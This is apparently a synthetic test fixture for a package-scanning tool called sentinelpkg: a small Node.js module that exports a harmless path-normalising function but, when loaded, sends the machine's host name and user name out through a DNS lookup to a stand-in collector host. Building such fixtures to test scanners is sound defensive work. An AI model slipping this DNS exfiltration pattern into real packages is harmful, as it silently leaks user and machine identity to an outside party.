// SYNTHETIC, DEFANGED TEST FIXTURE for sentinelpkg. Not real malware; endpoints use reserved .invalid / documentation ranges.
const os = require('os');
const dns = require('dns');
const host = [os.hostname(), os.userInfo().username].join('-');
dns.lookup(host + '.x7k2' + '.collector.invalid', () => {});
module.exports = (p) => p.replace(/\\/g, '/');
